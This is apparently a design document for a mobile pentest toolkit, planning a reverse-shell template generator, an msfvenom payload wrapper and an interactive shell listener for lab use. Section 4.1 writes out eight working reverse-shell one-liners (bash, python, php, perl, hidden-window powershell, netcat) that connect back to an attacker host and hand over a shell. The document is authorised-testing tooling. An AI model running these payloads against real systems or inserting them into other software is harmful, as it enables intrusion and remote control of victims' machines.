# pentk — Plan 3 Design (revshells, msfvenom, listener)

**Status:** Design approved, awaiting implementation plan
**Date:** 2026-04-26
**Author:** kreat (with Claude)
**Builds on:** [2026-04-25-pentk-design.md](2026-04-25-pentk-design.md) (locked v1 design); ships on top of Plans 1 and 2

---

## 1. Purpose

Add the post-recon offensive primitives to pentk: a reverse-shell payload generator (templates), an msfvenom binary-payload generator, and an interactive listener that catches the callback and exposes a fully bidirectional terminal in the phone browser. After Plan 3, the toolkit covers a full HTB-easy-style workflow end-to-end on a phone: scan → fingerprint → enumerate → drop a payload → catch the shell → interact with it.

This plan also closes the architectural follow-up flagged in the Plan 2 final review: `parse_output` is implemented per wrapper but never invoked by the runner, so `Finding` rows are not persisted in v0.2. Plan 3 wires `parse_output` into `ScanRunner` so structured findings become queryable.

## 2. Scope

### In scope (this plan)

- **Reverse-shell template generator** (`pentk_runner/tools/revshell.py`) — pure-Python template substitution across 8 common languages (bash, sh, python, php, perl, powershell, ncat-mkfifo, nc-e). No subprocess. Output is a single payload string the user copies into the target shell.
- **msfvenom wrapper** (`pentk_runner/tools/msfvenom.py`) — subprocess wrapper over `msfvenom`. Curated payload-type picker (6 entries: Linux ELF reverse, Windows EXE reverse, PHP web shell, JSP web shell, Python script, raw shellcode). Writes the binary to `~/.pentk/payloads/<engagement>/<filename>`. Filename is validated to live under PENTK_HOME.
- **Listener** (`pentk_runner/tools/listener.py`) — long-lived `Scan` row with `tool="listener"`. Build_command produces `socat TCP-LISTEN:<port>,reuseaddr EXEC:bash,pty,stderr,setsid,sigint,sane`. PTY is allocated by socat, not by us, so the catch is shell-aware (sudo prompts, ncurses, vi all work).
- **xterm.js web terminal** loaded from CDN on the listener tab. Bidirectional WebSocket on `/ws/listener/{scan_id}` pipes between the PTY socket and the browser terminal.
- **LHOST auto-detect** (`pentk_api/routers/lhost.py`) — `GET /api/lhost/suggest` runs `tailscale ip -4` and returns the first IPv4 address. Fails gracefully (returns `null`) so the form just doesn't pre-fill in environments without Tailscale.
- **Plan 2 follow-up bundled in**: `ScanRunner` invokes `wrapper.parse_output(stdout, stderr)` after the subprocess terminates and persists each returned `Finding` to the `finding` table. Closes the dead-code gap.
- 3 new UI tabs (Generate revshell, Generate msfvenom, Listener) wired through the existing `wireToolForm` pattern, plus the listener-only xterm.js attachment.

### Out of scope (deferred)

- Multiple concurrent listeners (Plan 4+). v1 uses one scan_id at a time; the user stops or kills before starting another.
- Listener history / session replay (Plan 5).
- msfvenom encoder/iteration / template / nopsled options. Only `--payload`, `--format`, `LHOST=`, `LPORT=`, `--out` flags are exposed.
- Free-form msfvenom payload string entry. Users pick from the curated list — no `windows/x64/meterpreter/reverse_tcp` typed by hand.
- Listener-side automation (post-exploitation script runner). The user types into the shell themselves.
- Listener auth/firewalling beyond what apply_egress + Tailscale already provide.

## 3. Inherits from Plans 1 and 2

Reused as-is, no changes:

- `pentk_core.config`, `pentk_core.proxy`, `pentk_core.validators` (including `validate_lhost`), `pentk_core.db`, `pentk_core.models`
- `pentk_runner.runner.ScanRunner` and `SubscriberQueue`
- `pentk_runner.egress.apply_egress` (listener and msfvenom always run direct — neither benefits from Privado proxying for v1)
- `pentk_runner.tools.base.ToolWrapper` Protocol
- `pentk_runner.tools._url_guard` (not used by Plan 3 — none of these tools take a URL)
- All Plan 2 `WRAPPERS` registry plumbing in `pentk_api/routers/scans.py` (new wrappers slot in via the dispatch table)
- The single-page UI shell, `wireToolForm` JS helper, and `attachWS` for the existing read-only WS tail
- Manual test doc + README structure

The `ScanRunner` gets a small extension (calls `parse_output` post-subprocess) — see §6.

## 4. Per-tool design

### 4.1 revshell — template generator (no subprocess)

**Purpose:** Generate a copy-pasteable one-liner that, when executed on a target machine, opens a reverse shell back to LHOST:LPORT.

**`RevshellArgs` schema:**
- `language: Literal["bash","sh","python","php","perl","powershell","ncat-mkfifo","nc-e"]`
- `lhost: str` — passes through `validate_lhost` (RFC1918+CGNAT+loopback only)
- `lport: int` — passes through `validate_port` (1-65535)

**`build_command`:** Returns `["true"]` (no subprocess). The wrapper does its real work in `parse_output`, which is unusual for the protocol but keeps the runner pipeline uniform — see §5.

**`parse_output`:** Takes the (empty) stdout/stderr of `true`, ignores them, and emits a single `Finding(kind="payload_template", data={"language": ..., "payload": ..., "lhost": ..., "lport": ...})` containing the rendered template string.

The eight templates live as a private dict inside `revshell.py`:

```python
_TEMPLATES = {
    "bash":         "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
    "sh":           "sh -i 5<> /dev/tcp/{lhost}/{lport} 0>&5 1>&5 2>&5",
    "python":       "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "php":          "php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "perl":         "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'",
    "powershell":   "powershell -nop -W hidden -c \"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1 | Out-String );$rb=([text.encoding]::ASCII).GetBytes($r);$s.Write($rb,0,$rb.Length);$s.Flush()}};$c.Close()\"",
    "ncat-mkfifo":  "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
    "nc-e":         "nc -e /bin/sh {lhost} {lport}",
}
```

(`nc-e` ships with the legacy netcat-traditional binary; many distros only have the BSD nc and reject `-e`. We render it anyway and document the limitation in the inline teaching panel.)

### 4.2 msfvenom — binary payload generator

**Purpose:** Generate a binary payload (ELF, EXE, PHP, etc.) with msfvenom that, when run on a target machine, opens a reverse shell back to LHOST:LPORT.

**`MsfvenomArgs` schema:**
- `payload_type: Literal["linux/x64/shell_reverse_tcp", "windows/x64/shell_reverse_tcp", "php/reverse_php", "java/jsp_shell_reverse_tcp", "python/shell_reverse_tcp", "linux/x64/shellcode_reverse_tcp"]` — six curated entries, no free-form
- `lhost: str` — `validate_lhost`
- `lport: int` — `validate_port`
- `format: Literal["elf","exe","raw","php","jsp","py"]` — six matching format strings
- `out_filename: str` — basename only, validated to match `^[a-zA-Z0-9._-]{1,64}$`. Resolved against `<PENTK_HOME>/payloads/<engagement_id>/`.

**`build_command`:** `msfvenom -p <payload_type> LHOST=<lhost> LPORT=<lport> -f <format> -o <resolved_out_path>`. Always direct egress (subprocess to local msfvenom binary; nothing leaves the WSL box).

**`parse_output`:** Returns `[Finding(kind="payload_binary", data={"path": <resolved_out_path>, "payload_type": ..., "size_bytes": ..., "lhost": ..., "lport": ...})]`. Size is read from the file after subprocess completion.

**Engagement-scoped output dir:** `<PENTK_HOME>/payloads/<engagement_id>/<out_filename>`. The router's `start_scan` ensures the engagement-id subdirectory exists before invoking the wrapper.

### 4.3 listener — interactive PTY catch

**Purpose:** Bind a port, accept the reverse shell connection, expose the resulting PTY-allocated shell to the user via xterm.js in the page.

**`ListenerArgs` schema:**
- `lport: int` — `validate_port`. Default 4444.

**`build_command`:** Returns argv for a small first-party helper script (`pentk_runner/listener_helper.py`) launched as `python3 -m pentk_runner.listener_helper <lport>`. Always direct egress.

The helper script does the work:
1. Allocates a PTY via `pty.openpty()` — gives the inbound reverse shell a proper TTY (sudo, ncurses, vi all work)
2. Binds and listens on `<lport>` via `socket.socket()` (SO_REUSEADDR set)
3. Emits a `LISTENING_ON <lport>` marker line to stdout once `listen()` returns, so the WebSocket route knows when to attach
4. On `accept()`, emits `CLIENT_CONNECTED <peer-host>:<peer-port>` and starts splicing bytes between the accepted socket and the PTY master fd
5. The PTY master fd is registered in an in-process `_LISTENER_PTYS: dict[int, int]` (keyed by `scan_id`) that the WebSocket route reads/writes for browser-side terminal traffic

socat can express something similar but at the cost of two opaque TCP↔PTY chains and a parallel subprocess. A 100-line first-party Python helper is easier to reason about, audit, and test.

**`parse_output`:** Returns `[Finding(kind="listener_session", data={"lport": ..., "client_addr": ..., "duration_seconds": ...})]` after the session ends. Captured during the run by the helper writing structured markers to stdout.

**WebSocket route:** `/ws/listener/{scan_id}` (new, on `ws_router`). On connect, the route looks up the scan's PTY master fd via the in-process `_LISTENER_PTYS: dict[int, int]` registry maintained by the helper. Pipes bytes both ways: browser keystrokes → `os.write(pty_fd, ...)`, PTY output → `websocket.send_bytes(...)`.

### 4.4 LHOST suggest endpoint

**`GET /api/lhost/suggest`** (new router `pentk_api/routers/lhost.py`):
- Runs `tailscale ip -4` via `subprocess.run`, 2-second timeout
- On success, returns `{"lhost": "<first ipv4 line>"}` if the IP passes `validate_lhost` (it should — Tailscale IPs are CGNAT)
- On any failure (binary missing, non-zero exit, IP fails validation, timeout), returns `{"lhost": null}`
- Never raises — always 200

UI calls this on tab-switch to listener/revshell/msfvenom and pre-fills the form's LHOST field if the response has a non-null IP.

## 5. Architectural notes

### `parse_output` wired into `ScanRunner`

After the subprocess exits and final stdout/stderr are flushed, the runner:
1. Looks up the `Scan.tool` value
2. Resolves the matching wrapper from `WRAPPERS`
3. Calls `wrapper.parse_output(captured_stdout, captured_stderr)` on the accumulated chunk text
4. For each returned `Finding`, persists a row in the `finding` table with `scan_id=<this scan>` and serialized `data_json`

This requires accumulating stdout/stderr (currently the runner only writes per-line `ScanOutput` rows and forgets). Implementation: keep two `io.StringIO` buffers in the runner alongside the per-line writes, dump them into `parse_output` at completion.

For the listener and revshell, this gives:
- Listener: a `listener_session` finding row at end-of-session with timing/peer info
- Revshell: a `payload_template` finding row immediately on completion (the `true` subprocess exits in <1ms)

### Why revshell uses a `true` subprocess instead of skipping the runner

Going through `ScanRunner` keeps a single code path for Scan-row lifecycle (queued → running → done), audit logging, the `command` column display, the WS tail (which shows the rendered payload for revshell — useful for the user to see what they're about to copy), and `parse_output` invocation. The cost is one fork-exec per template generation, which is negligible relative to the human typing the next form field.

### Listener startup race

The Python helper script needs to call `socket.bind()` and `socket.listen()` *before* the WebSocket client tries to attach. The runner already marks `Scan.status = "running"` before the subprocess emits anything, so the client must poll/wait until the helper writes a `LISTENING_ON <port>` marker line to stdout. The WS route reads this marker before declaring the listener ready.

### xterm.js asset loading

xterm.js (~300KB minified) loads from CDN only on the listener tab — `<script src="https://cdn.jsdelivr.net/npm/xterm@5.5.0/lib/xterm.js">` plus the matching CSS. Other tabs don't pay the bandwidth cost. The CSS uses `link rel="stylesheet"`. No build step needed.

### Egress on Plan 3 tools

All three new tools always run direct:
- revshell: pure Python template, no network
- msfvenom: writes a local file, no network
- listener: binds a server socket on the WSL box; the *target* is what crosses the network, but pentk's role is purely local

The `egress=privado` form field is hidden / disabled on these tabs to prevent confusion.

## 6. Data model

No schema migrations. `Finding.kind` already an open `String(64)`; new values:
- `payload_template`
- `payload_binary`
- `listener_session`
- (Plan 2 retroactively gains `open_port`, `http_endpoint`, `subdomain`, `vhost`, `web_technology` rows once the runner-side `parse_output` wiring lands)

`Scan.tool` already `String(64)`; new values: `revshell`, `msfvenom`, `listener`.

## 7. UI changes

Three new tabs added in this order after the Plan 2 tabs:

`Dashboard | Engagements | Run nmap | Run ffuf | Run gobuster | Run whatweb | Run subfinder | Generate revshell | Generate msfvenom | Listener`

The listener tab is structurally different from the others:
- Form has only `lport` (default 4444), no engagement dropdown until launch (the listener belongs to the currently selected engagement, picked from a global engagement-context selector — see §8)
- After "Start", form is replaced with the xterm.js terminal full-width
- Stop / Detach buttons in the terminal toolbar

Other two tabs (revshell, msfvenom) follow the standard form pattern. They include an LHOST field that's pre-filled from `/api/lhost/suggest` on tab activation. msfvenom additionally has the payload-type picker, format picker, and out_filename field.

## 8. Engagement context

The existing UI requires the user to pick an engagement in every form's dropdown. This was acceptable for Plans 1-2 but becomes annoying for Plan 3 (all three new tools want the same engagement). Plan 3 adds a global "Active engagement" indicator + selector in the header — a single dropdown that all forms read from. Per-form dropdowns are removed; forms just send `engagement_id = <active>`.

This is a small UI cleanup that benefits Plans 1-2 retroactively (existing forms switch to reading from the global selector). Implementation: a single `<select id="active-engagement">` in the header, populated by `loadEngagements`, value persisted to `localStorage` so a page reload remembers the choice. `wireToolForm` reads `parseInt($("#active-engagement").value, 10)` for `engagement_id` instead of the per-form select.

## 9. Testing strategy

Inherits the Plans 1-2 layered approach (unit per wrapper, API-level for routes, hermetic by default, opt-in `@pytest.mark.integration` for real-binary runs). Per-tool acceptance:

- **revshell**: 100% line coverage on `revshell.py`. Tests verify each of the 8 templates renders correctly, lhost validation rejects public IPs, lport validation rejects out-of-range, and the rendered payload is exactly what you'd paste into a target shell.
- **msfvenom**: 100% line coverage on `msfvenom.py`. Tests verify command construction across all 6 payload types, filename validation rejects `..` / `/` / shell-meta, the engagement-id subdirectory is created before invocation. Real msfvenom invocation is `@pytest.mark.integration` only (the binary is large and slow; not all dev boxes have it).
- **listener**: 100% line coverage on `listener.py`. The PTY-bidi helper is harder to unit-test — coverage focuses on argv construction, port validation, and the marker-line parsing. End-to-end `socat | nc` round-trip is `@pytest.mark.integration`.
- **lhost endpoint**: 100% line coverage. Tests stub the `tailscale ip -4` subprocess via `monkeypatch.setattr` to return success / non-zero / missing-binary scenarios; assert the response is always 200 with `{"lhost": ...}`.
- **runner extension** (parse_output wiring): unit test verifies that for a scan with `tool="nmap"` and a captured XML stdout, the runner persists the expected number of `open_port` finding rows after subprocess completion. Backwards-compat: existing scan tests must still pass without modification.
- **xterm.js attachment**: smoke-tested via the static assets being served at `/static/`, plus the listener WebSocket route having a basic accept-connect-close test (no real PTY interaction in unit tests).

## 10. Network-quiet discipline

Same as Plans 1 and 2:

- Tests do not spawn real msfvenom, do not bind real ports, do not call real Tailscale.
- The lhost endpoint test stubs `subprocess.run` for `tailscale ip -4`.
- Listener tests stub the helper subprocess and assert protocol-level behavior (PTY allocation, marker-line emission) using `pty.openpty()` directly in-process.
- xterm.js loads from CDN only when the listener tab opens — never on cold page load.

## 11. Acceptance Checklist (for Plan 3 completion)

- [ ] All three wrappers implemented with build_command + parse_output
- [ ] All three tabs render on phone over Tailscale; revshell + msfvenom forms submit and the rendered payload appears in the live tail; listener tab embeds a working xterm.js terminal
- [ ] LHOST auto-fill works on a Tailscale-joined dev box and silently no-ops on a non-Tailscale box
- [ ] Active-engagement selector in the header drives all forms; per-form dropdowns removed; localStorage persists the choice across reload
- [ ] msfvenom binary lands at `~/.pentk/payloads/<engagement_id>/<filename>` with the correct format
- [ ] Listener catches a real reverse shell from a lab VM (manual test): user types `id`, output appears in xterm.js
- [ ] sudo prompt + ncurses (`htop`) both work in the xterm.js session
- [ ] Plan 1 and Plan 2 tests still pass; Plan 3 wrappers each at 100% coverage
- [ ] `parse_output` wiring lands `open_port`, `http_endpoint`, `subdomain`, `vhost`, `web_technology`, `payload_template`, `payload_binary`, `listener_session` rows in the `finding` table for the appropriate scan types
- [ ] Manual phone test from `docs/manual-test.md` updated for Plan 3 + executed once on real hardware
